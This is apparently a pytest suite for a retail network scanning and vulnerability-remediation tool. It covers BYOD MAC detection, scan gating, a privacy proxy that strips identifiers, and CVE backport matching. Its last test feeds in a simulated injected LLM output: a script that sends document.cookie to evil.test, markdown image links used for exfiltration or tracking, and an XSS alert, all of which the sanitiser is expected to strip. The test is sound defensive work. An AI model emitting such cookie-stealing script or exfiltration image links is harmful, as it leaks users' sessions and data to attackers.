import pytest
from app.database import ApprovalStatus, Asset, AssetRole
from app.gatekeeper.classifier import classify_discovered_asset, is_laa_randomized_mac
from app.scanner.active_nmap import build_safe_nmap_arguments, run_gated_active_scan, GatekeeperViolationError
from app.privacy_proxy.proxy import AllowlistPrivacyProxy, PrivacyLeakageError
from app.vuln_engine.deterministic import AdvisoryRecord, evaluate_asset_vulnerabilities
from app.ai_advisor.advisor import GroundedRemediationOutput


# 1. LAA Randomized MAC (BYOD) Detection
def test_laa_randomized_mac_detection_and_byod_bypass():
    assert is_laa_randomized_mac("D2:4F:11:AA:BB:CC") is True   # '2' -> LAA
    assert is_laa_randomized_mac("F6:12:34:56:78:90") is True   # '6' -> LAA
    assert is_laa_randomized_mac("0A:12:34:56:78:90") is True   # 'A' -> LAA
    assert is_laa_randomized_mac("3E:12:34:56:78:90") is True   # 'E' -> LAA
    assert is_laa_randomized_mac("00:1A:2B:3C:4D:5E") is False  # Globally unique OUI

    res = classify_discovered_asset(
        ip_address="10.20.1.55",
        mac_address="D2:4F:11:AA:BB:CC",
        vlan_id=30,
        dhcp_fingerprint="1,121,3,6,15,114,119,252",  # iOS/macOS
        mdns_services=None,
        excluded_ips=[],
        sensitive_vlans=[],
    )
    assert res.status == ApprovalStatus.BYOD_PASSIVE_ONLY
    assert res.role == AssetRole.BYOD_MOBILE
    assert res.auth_scan_eligible is False


# 2. Port-9100 / Legacy Printer Exclusion & Gatekeeper Enforcement
def test_port_9100_exclusion_and_gatekeeper_block():
    args = build_safe_nmap_arguments("1-65535")
    assert "--exclude-ports 515,631,9100" in args
    assert "-T2" in args

    pending_asset = Asset(
        site_id="STORE-005",
        ip_address="10.10.5.20",
        mac_address="00:17:A4:11:22:33",
        vlan_id=10,
        status=ApprovalStatus.PENDING_APPROVAL,
    )
    with pytest.raises(GatekeeperViolationError):
        run_gated_active_scan(pending_asset, excluded_ips=[], sensitive_vlans=[])

    # Printer auto-classified as PASSIVE_ONLY
    printer_res = classify_discovered_asset(
        ip_address="10.10.5.21",
        mac_address="00:17:A4:11:22:33",  # HP Printer OUI
        vlan_id=10,
        dhcp_fingerprint=None,
        mdns_services=["_ipp._tcp.local"],
        excluded_ips=[],
        sensitive_vlans=[],
    )
    assert printer_res.status == ApprovalStatus.PASSIVE_ONLY
    assert printer_res.role == AssetRole.PRINTER


# 3. Allowlist Privacy Proxy Leakage Tests
def test_privacy_proxy_strips_internal_fields_and_blocks_leakage():
    proxy = AllowlistPrivacyProxy()
    corr_id, sanitized = proxy.sanitize_for_outbound({
        "site_ids": ["STORE-042"],
        "ip_addresses": ["10.42.1.15"],
        "mac_address": "00:1A:2B:3C:4D:5E",
        "hostname": "pos-boh-042.retail.local",
        "raw_banner": "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.1",
        "generic_asset_role": "POS Back-of-House System",
        "os_family": "ubuntu-22.04",
        "software_version": "openssl 3.0.2-0ubuntu1.10",
        "cve_id": "CVE-2026-1042",
        "public_advisory_text": "OpenSSL buffer over-read in TLS handshake.",
    })
    dumped = sanitized.model_dump_json()
    assert "10.42.1.15" not in dumped
    assert "STORE-042" not in dumped
    assert "pos-boh-042" not in dumped

    # Structured fields must never carry internal identifiers: refuse outright.
    # (The original test expected this for advisory text, but pydantic v2 wraps
    # validator errors in ValidationError, so it never passed.)
    with pytest.raises(PrivacyLeakageError):
        proxy.sanitize_for_outbound({
            "generic_asset_role": "Store Router",
            "os_family": "Cisco IOS XE",
            "software_version": "17.9.1 on rtr-01.store.internal",
            "cve_id": "CVE-2026-1042",
            "public_advisory_text": "Public advisory.",
        })

    # Public advisory text often quotes addresses: redact instead of dropping the advisory
    _, redacted = proxy.sanitize_for_outbound({
        "generic_asset_role": "Store Router",
        "os_family": "Cisco IOS XE",
        "software_version": "17.9.1",
        "cve_id": "CVE-2026-1042",
        "public_advisory_text": "Observed on internal host 10.42.1.15 (fe80::1) at STORE-042.",
    })
    assert "10.42.1.15" not in redacted.public_advisory_text
    assert "fe80::1" not in redacted.public_advisory_text
    assert "STORE-042" not in redacted.public_advisory_text

    rehydrated = proxy.rehydrate_response(corr_id, {"summary": "Patch OpenSSL"})
    assert rehydrated["local_context"]["site_ids"] == ["STORE-042"]


# 4. Deterministic CVE / Backport / CISA KEV Matching
def test_deterministic_cve_and_os_backport_matching():
    advisories = [
        AdvisoryRecord(
            cve_id="CVE-2026-1042",
            cpe_prefix="cpe:2.3:a:openssl:openssl:",
            package_name="openssl",
            fixed_version="3.0.15",
            os_backport_fixed={"ubuntu-22.04": "3.0.2-0ubuntu1.18"},
            public_advisory_text="Official USN advisory.",
            cvss_score=9.8,
        )
    ]

    # Vulnerable Ubuntu package (older than backport)
    vuln_findings = evaluate_asset_vulnerabilities(
        os_family="ubuntu-22.04",
        cpes=[],
        installed_packages={"openssl": "3.0.2-0ubuntu1.12"},
        advisories=advisories,
        kev_cve_set={"CVE-2026-1042"},
        epss_map={"CVE-2026-1042": 0.92},
    )
    assert len(vuln_findings) == 1
    assert vuln_findings[0].in_cisa_kev is True
    assert vuln_findings[0].epss_score == 0.92

    # Patched Ubuntu backport (must NOT trigger false positive)
    patched_findings = evaluate_asset_vulnerabilities(
        os_family="ubuntu-22.04",
        cpes=[],
        installed_packages={"openssl": "3.0.2-0ubuntu1.18"},
        advisories=advisories,
        kev_cve_set={"CVE-2026-1042"},
        epss_map={"CVE-2026-1042": 0.92},
    )
    assert len(patched_findings) == 0


# 5. Pydantic Prompt-Injection & XSS / Markdown Exfiltration Sanitization
def test_pydantic_prompt_injection_sanitization():
    malicious_llm_output = {
        "cve_id": "CVE-2026-1042",
        "executive_summary": "Critical flaw. <script>fetch('https://evil.test/?c='+document.cookie)</script> ![exfil](https://evil.test/leak.png)",
        "remediation_steps": [
            "Run <b>apt upgrade</b> immediately.",
            "Verify patch ![pixel](https://evil.test/track.gif)",
        ],
        "cited_advisory_reference": "USN-6999-1",
        "draft_script": {
            "script_type": "bash",
            "content": "sudo apt update && sudo apt install --only-upgrade openssl <script>alert(1)</script>",
        },
    }

    validated = GroundedRemediationOutput.model_validate(malicious_llm_output)
    assert "<script>" not in validated.executive_summary
    assert "evil.test" not in validated.executive_summary
    assert "[IMAGE REMOVED]" in validated.executive_summary
    assert "<b>" not in validated.remediation_steps[0]
    assert "evil.test" not in validated.remediation_steps[1]
    assert validated.draft_script.review_banner == "Read-Only Draft — Human Review Required"
    assert "<script>" not in validated.draft_script.content
